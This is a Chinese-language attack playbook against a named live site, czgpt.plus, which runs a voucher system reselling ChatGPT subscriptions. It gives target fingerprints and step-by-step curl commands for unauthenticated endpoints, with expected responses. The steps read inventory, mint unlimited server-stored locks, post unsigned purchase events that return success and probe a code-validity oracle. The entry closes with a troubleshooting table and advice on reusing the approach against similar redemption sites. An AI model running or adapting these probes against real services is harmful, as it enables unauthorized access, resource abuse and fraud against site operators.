# czgpt.plus「KM 兑换凭证系统」零鉴权业务端点集

## 目标指纹（先确认再打）

- `Server: openresty`；`GET /openapi.json` 可读，`info.title=KM 兑换凭证系统`、`info.version=8.20.1`。
- `/static/admin.js` 内含 productId 白名单：`oai.chatgpt.plus` / `oai.chatgpt.prolite` / `oai.chatgpt.pro`。
- 后台 `/api/v1/admin/*` 用 `X-Admin-Token`；本条全部端点均**不需要**该头。
- 关联：同站 OpenAPI 全量拓扑见库内条目 `czgpt-plus-openapi-docs-anon-admin-topology-expose`（199 路径 / 227 操作 / 192 schema），本条只记录四组实际业务端点。

## 前置条件

- 零账号 / 零 Cookie / 零 Token / 无 `X-Admin-Token`。
- 优先直连（`curl --noproxy '*'`）；平台代理可能改写响应或降级（本类目标常见假阴性）。本轮已在「经平台 CONNECT 代理」与「`--noproxy` 直连」双通道各复现一次，结论一致。
- 串行 ≥2s；只做只读与空体/假值验证，不批量枚举真实凭证、不调用 `kami/use|reuse|finished-products/redeem`。

## 步骤 1：库存档位零鉴权读取

```bash
T=https://<target>
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'

curl -sS -k --noproxy '*' -A "$UA" \
  "$T/api/v1/android-rc/inventory?productId=oai.chatgpt.plus"
```

期望：

```json
HTTP 200 / 131B
{"code":0,"message":"success","data":{"productId":"oai.chatgpt.plus","credentialType":"android_rc","level":"medium","label":"中"}}
```

对照：

- `productId=oai.chatgpt.prolite` → `level=none` / `label=无`
- `productId=oai.chatgpt.pro` → `level=none` / `label=无`
- `productId=ZZQFAKE9911` → `200 {"code":40001,"message":"unsupported productId","data":null}`（证明是真实白名单，不是通配响应）
- 不带 `productId` → `422 {"detail":[{"type":"missing","loc":["query","productId"],"msg":"Field required"}]}`（参数门真实）

## 步骤 2：pre-purchase 锁无限铸造

```bash
curl -sS -k --noproxy '*' -A "$UA" -X POST \
  "$T/api/v1/purchaseToken/prePurchaseToken" \
  -H 'Content-Type: application/json' -d '{}'
```

期望：

```json
HTTP 200 / 296B
{"code":0,"message":"success","data":{
  "accepted":true,
  "lockId":"088d1d71306d4b298f7b5aac5d29a9c0",
  "prePurchaseToken":"088d1d71306d4b298f7b5aac5d29a9c0",
  "token":"088d1d71306d4b298f7b5aac5d29a9c0",
  "key":"pre_purchase_token:088d1d71306d4b298f7b5aac5d29a9c0",
  "ttl":600,"expiresIn":600,"stored":true}}
```

判据：

- 空体 `{}` 即 `accepted:true`、`stored:true`、32 位 hex `lockId`、`ttl=600`；
- 重复发每次换发新 `lockId`，无频控、无身份绑定；
- 带 `{"productId":...,"orderId":...,"accountId":...}` 仍返回新 lock（请求体内容被忽略）；
- 无 body → `422`（参数门真实，非通配 200）。

**响应字段本身就是信息泄露**：`key` 直接回吐服务端存储命名空间 `pre_purchase_token:<uuid>`，`ttl/expiresIn` 给出精确过期，说明写的是 Redis 键而非业务表。

**危害边界（openapi 自述 + 实测双证）**：`/openapi.json` 明确该 token 「不是真实 Google purchaseToken、不产生可兑换库存」；响应中也不含任何兑换码/卡密字段。因此本条止于「匿名可无限铸造服务端落库对象（资源消耗/非预期写）」，**不构成零元取卡**。

### 步骤 3：Google Play 采购事件写口

```bash
# 扁平体：业务层拒绝
curl -sS -k --noproxy '*' -A "$UA" -X POST \
  "$T/api/v1/google-play/purchase-events" -H 'Content-Type: application/json' \
  -d '{"orderId":"ZZQFAKE20261111ORD001","productId":"oai.chatgpt.plus","purchaseToken":"zzqfakepurchasetoken9911","packageName":"com.openai.chatgpt","eventType":"PURCHASE"}'
# → 200 {"code":40001,"message":"invalid request body","data":null}

# 空体：同样被业务层拒（40001，而不是 401/403 —— 说明没有鉴权层）
curl -sS -k --noproxy '*' -X POST "$T/api/v1/google-play/purchase-events" \
  -H 'Content-Type: application/json' -d '{}'
# → 200 / 59B {"code":40001,"message":"invalid request body","data":null}

# 嵌套体：零签名回 success
curl -sS -k --noproxy '*' -A "$UA" -X POST \
  "$T/api/v1/google-play/purchase-events" -H 'Content-Type: application/json' \
  -d '{"purchase":{"orderId":"ZZQFAKE20261111ORD002","productId":"oai.chatgpt.plus","purchaseToken":"zzqfakepurchasetoken9911"},"eventType":"PURCHASE"}'
# → 200 {"code":0,"message":"success","data":{"accepted":true}}
```

OpenAPI 对该端点的描述逐字：`Upserts an android_rc credential by purchase.orderId.`

注意：扁平体被拒、嵌套体接收，说明是**业务层**真实解析，不是全站兜底。但 `accepted:true` 不等于凭据已铸出，必须做步骤 4 的交叉验证。

### 步骤 4：交叉验证 —— 凭据是否真的落库

```bash
curl -sS -k --noproxy '*' -A "$UA" -X POST \
  "$T/api/v1/kami/status" -H 'Content-Type: text/plain' \
  --data-binary $'ZZQFAKE20261111ORD002\nZZQFAKE20261111ORD001'
```

期望：两个元素均 `status=not_found`、`type=recharge`、`content=null`、`bound_email=null`、`bound_account_id=null`、`used_at=null`（43 字段完整）。

判据：若为 `not_found`，说明步骤 3 的 `accepted:true` **没有**把自造 orderId 落成可查凭据，报告不能写「零支付取凭证成功」。

### 步骤 5：成品卡校验 oracle + 全局库存计数

```bash
curl -sS -k --noproxy '*' -A "$UA" -X POST \
  "$T/api/v1/kami/finished-products/validate" -H 'Content-Type: application/json' \
  -d '{"text":"ZZQFAKE20261111CODE01"}'
```

期望：

```json
HTTP 200 / 163B
{"items":[{"code":"ZZQFAKE20261111CODE01","state":"invalid","reason":"不是 EP 成品兑换凭证","content":null}],
 "unused_count":0,"used_count":0,"available_count":4}
```

判据：

- 假码 `state=invalid`、`content=null`（未泄露成品卡内容）；
- 每次响应都返回全局 `available_count`（本例=4），构成库存计数泄露；
- 对任意假码逐码回 `state/reason`，构成零鉴权码有效性 oracle。

## 判据汇总（五条缺一不可）

1. 真 productId 回 `level/label`，假 productId 回 `unsupported productId`；
2. 空体 `{}` 回 `accepted:true` + `stored:true` + 32 位 hex `lockId` + `ttl=600` + `key=pre_purchase_token:<uuid>`；
3. 采购事件嵌套体回 `accepted:true`，扁平体/空体回 `invalid request body`（无 401/403 即证无鉴权层）；
4. 自造 orderId 在 `kami/status` 为 `not_found`（未铸出凭据）；
5. 假码在 `finished-products/validate` 为 `state=invalid` / `content=null`，但 `available_count` 为真实整数。

## 常见失败原因

| 现象 | 原因 / 处理 |
|---|---|
| 401/403 | 当前版本已给该端点加鉴权，或打错 API 域（应打统一 API 域而非前端域名） |
| 真 productId 也回 `unsupported productId` | 白名单版本不同；重新从 `/static/admin.js` 取当前取值 |
| 扁平体也回 `accepted:true` | 解析分支与本文不同；仍以 `kami/status` 能否查到为准 |
| `available_count` 每次都 0 | 库存确实为空，oracle 仍成立，但不能主张有库存 |
| 代理 502/HTML/改写 | 改 `--noproxy '*'` 直连复测（本轮已双通道对照，结论一致） |
| 把 `accepted:true` 当发卡成功 | 必须做步骤 4；未落库就是未命中 |

## 影响边界（如实）

- **已实证**：四端点全部真实零鉴权可达（非 401/403、非空壳、非通配兜底；枚举门/参数门/方法门均真实）；匿名者可读库存档位与全局可用计数、可无限铸造 600s stored lock（响应回吐 Redis 键名与 TTL）、可让采购事件写口回 success。
- **未实证**：未取得任何真实凭据内容（`content` 恒 null）、未读到任何凭据 id、未让 `available_count` 增长、未取得卡库/订单/用户数据；「零支付取凭证」未达成。
- 定级 medium：写口与资源铸造面真实存在，但未打通到真实凭据。
- 复用面：任何返回 `{code,message,data}` 结构的 FastAPI 系兑换/充值站，先打 `/openapi.json` 看 `securitySchemes` 是否为空（全站零声明是强信号），再按上述「非法输入应得 4xx 业务码而非 401」的二分法判活。